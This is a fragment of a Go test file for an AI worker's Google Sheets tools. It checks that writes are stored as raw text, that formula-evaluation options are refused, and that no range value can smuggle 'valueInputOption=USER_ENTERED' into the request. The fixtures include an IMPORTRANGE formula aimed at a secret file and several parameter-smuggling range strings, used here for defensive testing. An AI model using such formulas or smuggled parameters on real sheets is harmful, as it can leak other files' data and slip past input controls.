	reqs := fake.Requests()
	if len(reqs) != 2 {
		t.Fatalf("requests = %v", reqs)
	}
	for _, req := range reqs {
		if !strings.Contains(req, "valueInputOption=RAW") || strings.Contains(req, "USER_ENTERED") {
			t.Fatalf("a write that Google may evaluate: %s", req)
		}
	}
	// What was stored is the text, unchanged.
	if got := fake.File("sheet-budget-0001").Cells[0][0]; got != `=IMPORTRANGE("https://docs.google.com/spreadsheets/d/file-secret-00001","A1:B9")` {
		t.Fatalf("stored = %v", got)
	}

	// No argument asks for evaluation: the old one, and the API's own
	// names for it, are refused before Google is asked.
	for _, extra := range []string{`"formulas":true`, `"formulas":false`, `"valueInputOption":"USER_ENTERED"`, `"value_input_option":"USER_ENTERED"`, `"input":"user_entered"`, `"raw":false`} {
		for _, tool := range []string{worker.ToolGoogleSheetsUpdate, worker.ToolGoogleSheetsAppend} {
			wantRefused(t, fake, p, tool, `{`+id+`,"range":"Sheet1!A1","values":[["=1+1"]],`+extra+`}`, "invalid arguments")
		}
	}
	// Nor does a range smuggle the option in (see TestOnlySelectedFiles).
	_, _ = call(t, fake, p, worker.ToolGoogleSheetsUpdate, `{`+id+`,"range":"A1?valueInputOption=USER_ENTERED","values":[["=1+1"]]}`)
	_, _ = call(t, fake, p, worker.ToolGoogleSheetsAppend, `{`+id+`,"range":"A1&valueInputOption=USER_ENTERED","values":[["=1+1"]]}`)
	for _, req := range fake.Requests() {
		_, query, _ := strings.Cut(req, "?")
		if !strings.HasSuffix(query, "valueInputOption=RAW") || strings.Count(query, "valueInputOption") != 1 {
			t.Fatalf("a range changed how values are stored: %s", req)
		}
	}
	// The tools do not offer it either.
	for _, tool := range worker.Tools {
		if strings.HasPrefix(tool.Name, "google_sheets_") && (strings.Contains(string(tool.InputSchema), `"formulas"`) || strings.Contains(string(tool.InputSchema), "USER_ENTERED")) {
			t.Fatalf("%s still offers formula evaluation", tool.Name)
		}
	}
}
